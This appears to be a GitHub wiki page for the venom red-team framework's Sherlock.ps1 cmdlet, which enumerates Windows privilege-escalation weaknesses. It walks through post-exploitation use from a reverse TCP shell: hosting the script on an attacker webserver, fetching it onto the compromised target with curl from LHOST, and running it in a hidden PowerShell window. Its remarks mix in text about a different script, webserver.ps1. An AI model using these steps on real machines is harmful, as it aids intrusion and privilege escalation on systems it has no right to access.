![oki1](https://user-images.githubusercontent.com/23490060/103299743-23b7df00-49f5-11eb-8e34-798b7e2edfd9.png)<br /><br />

## :octocat: SYNOPSIS

<b><i>'Find missing software patchs (or vulnerabilitys) for privilege escalation on windows ( vista | 7 | 8 | 8.1 | 10 )'</i></b><br /><br />

   Author: <i>@_RastaMouse (Deprecated)</i><br />
   CmdLet: <i>@r00t-3xp10it (v1.3)</i><br />
   Tested Under: <i>Windows 10 (18363) x64 bits</i><br />
   Required Dependencies: <i>none</i><br />
   Optional Dependencies: <i>none</i><br />
   PS cmdlet Dev version: <i>v1.3</i><br /><br />

<b><i>What Is Privilege Escalation and Why Is It Important?</i></b><br />
Privilege escalation is the act of exploiting a bug, design flaw or configuration oversight in an operating system or software application to gain elevated access to resources that are normally protected from an application or user. The result is that an application with more privileges than intended by the application developer or system admin can perform unauthorized actions.<br />

Most computer systems are designed for use with multiple user accounts, each of which has abilities known as privileges. Common privileges include viewing and editing files, or modifying system files. Privilege escalation means a user receives privileges they are not entitled to. These privileges can be used to delete files, view private information, or install unwanted programs such as viruses. It usually occurs when a system has a bug that allows security to be bypassed or, alternatively, has flawed design assumptions about how it will be used.


<br />

## :octocat: Wiki Jump Links
**[1] - [Cmdlet Description](https://github.com/r00t-3xp10it/venom/wiki/cmdlet-to-download-files-from-compromised-target-machine#octocat-cmdlet-description)**<br />
**[2] - [Cmdlet Parameters](https://github.com/r00t-3xp10it/venom/wiki/cmdlet-to-download-files-from-compromised-target-machine#octocat-cmdlet-parameters)**<br />
**[3] - [Remarks|Final Notes](https://github.com/r00t-3xp10it/venom/wiki/cmdlet-to-download-files-from-compromised-target-machine#octocat-remarksfinal-notes)**<br />
**[4] - [Download Cmdlet](https://github.com/r00t-3xp10it/venom/wiki/cmdlet-to-download-files-from-compromised-target-machine#octocat-download-cmdlet)**<br />
**[5] - [Get-Help Cmdlet](https://github.com/r00t-3xp10it/venom/wiki/cmdlet-to-download-files-from-compromised-target-machine#octocat-download-cmdlet)**<br />
**[6] - [Report Issues](https://github.com/r00t-3xp10it/venom/issues)**<br /><br />

<br /><br />

## :octocat: Cmdlet Description

   CmdLet to find missing software patchs (or vulnerabilitys) for privilege escalation on windows ( <b><i>vista | 7 | 8 | 8.1 | 10</i></b> )<br />
   This CmdLet continues [@rasta-mouse](https://github.com/rasta-mouse) (Deprecated) Module with new 2020 CVE entrys and a new function to find missing security KB patches by comparing the list of installed patches againts Sherlock KB List entrys ($dATAbASE). This Cmdlet also Searchs for 'Unquoted service paths' (EoP vulnerability) and recursive search for folders with Everyone:(F) permissions (ACL)<br /><b><i>'The follow 3 steps describes how to use Sherlock post-auxiliary PS script on venom reverse tcp shells'</i></b><br /><br />

   1º - Place this cmdlet in attacker machine [apache2](https://httpd.apache.org/) webroot (bash prompt)<br />

        cp venom/aux/Sherlock.ps1 /var/www/html/Sherlock.ps1

   2º - Then upload the webserver using the reverse tcp shell prompt<br />

        cmd /c curl http://LHOST/Sherlock.ps1 -o %tmp%\Sherlock.ps1

   3º - Now remote execute webserver using the reverse tcp shell prompt<br />

        powershell -W 1 Import-Module -Name "$Env:TMP\Sherlock.ps1" -Force;Find-AllVulns

<br />

![oki3](https://user-images.githubusercontent.com/23490060/103300167-2a932180-49f6-11eb-8611-5e871129772c.png)<br /><br />

**[^] - [Jump to Top](https://github.com/r00t-3xp10it/venom/wiki/cmdlet-to-download-files-from-compromised-target-machine#octocat-synopsis)**<br />

<br /><br />

## :octocat: Cmdlet Parameters

|Function|Argument|Privileges|Description|Supported|
|---|---|---|---|---|
|Get-HotFixs|$null|🚶 UserLand|Find missing KB (HotFix) security packages|Windows ( vista \| 7 \| 8 \| 8.1 \| 10 )|

![oki1](https://user-images.githubusercontent.com/23490060/103299743-23b7df00-49f5-11eb-8e34-798b7e2edfd9.png)<br /><br />

|Function|Argument|Privileges|Description|Supported|
|---|---|---|---|---|
|Get-Paths|$null|🚶 UserLand|Find Unquoted service vuln paths (EoP)|Windows ( vista \| 7 \| 8 \| 8.1 \| 10 )|

![oki2](https://user-images.githubusercontent.com/23490060/103299968-b22c6080-49f5-11eb-975b-fcdd58e67252.png)<br /><br />

|Function|Argument|Privileges|Description|Supported|
|---|---|---|---|---|
|Get-Paths|ACL|🚶 UserLand|Search for folders with Everyone:(F) permissions|Windows (vista\|7\|8\|8.1\|10)|

![oki](https://user-images.githubusercontent.com/23490060/103298009-64adf480-49f1-11eb-85af-6ca53e79d44f.png)<br /><br />

|Function|Argument|Privileges|Description|Supported|
|---|---|---|---|---|
|Find-AllVulns|$null|🚶 UserLand|Scan pre-defined CVE's (EoP) using Sherlock `$dATAbASE|Windows (vista\|7\|8\|8.1\|10)|

![oki3](https://user-images.githubusercontent.com/23490060/103300167-2a932180-49f6-11eb-8611-5e871129772c.png)<br /><br />



![rasta-mouse-EOP](https://user-images.githubusercontent.com/23490060/102644892-7f62ac80-4159-11eb-8ad2-83eb7a3318af.png)<br />

<br /><br />

## :octocat: Remarks|Final Notes

- [x] A List of cmdline commands (**to execute in reverse tcp shell(s)**) can be found **[`here`](https://github.com/r00t-3xp10it/venom/wiki/CmdLine-&-Scripts-for-reverse-TCP-shell-addicts)**<br />
- [x] IN [<-**SPath**>] parameter declarations its **recomended** the use of double "..." quotes.
- [x] webserver.ps1 does not require admin privileges to work. **(But its limited by [`ACL permissions`](https://docs.microsoft.com/en-us/windows/win32/secauthz/access-control-lists) (R)(W))**<br />
- [x] IF not set any ip address to bind [<**-SBind**>] Then webserver.ps1 **auto-binds** the target host ip address.
- [x] All webserver.ps1 parameters are **[`NOT possitional`](https://devblogs.microsoft.com/scripting/the-problem-with-powershell-positional-parameters/)** It means that we can exec then in any order that we desire ..
- [x] The loop function stops **`=>`** IF 'python installation its found'. OR **`=>`** IF the nº of attemps 'set by [<**-SForce**>] is reached'
- [x] In reverse tcp shell (handler) exec the webserver using: `eg. powershell -W 1 -File "$env:TMP\webserver.ps1"` OR else **`.\webserver.ps1 [<-parameter>]`** command will **NOT** present any ouputs on reverse tcp shell handler.

![revtcp](https://user-images.githubusercontent.com/23490060/98631416-4b53ca80-2315-11eb-9db4-1182d37e3778.png)<br />
![keyloggerVoid](https://user-images.githubusercontent.com/23490060/101988009-137ed080-3c8f-11eb-96da-97a7574d9ecd.png)

**[^] - [Jump to Top](https://github.com/r00t-3xp10it/venom/wiki/cmdlet-to-download-files-from-compromised-target-machine#octocat-synopsis)**<br />

<br /><br />

## :octocat: Download Cmdlet

Wget Download|[Manual download](https://github.com/r00t-3xp10it/venom/blob/master/aux/webserver.ps1)

    wget https://raw.githubusercontent.com/r00t-3xp10it/venom/master/aux/webserver.ps1

## :octocat: Get-Help Cmdlet

    Get-Help .\webserver.ps1 -full

**URL:** [CmdLine & Scripts for reverse TCP shell addicts](https://github.com/r00t-3xp10it/venom/wiki/CmdLine-&-Scripts-for-reverse-TCP-shell-addicts)

<br />

**[^] - [Jump to Top](https://github.com/r00t-3xp10it/venom/wiki/cmdlet-to-download-files-from-compromised-target-machine#octocat-synopsis)**<br />

<br />

## :octocat: SSA RedTeam @2020
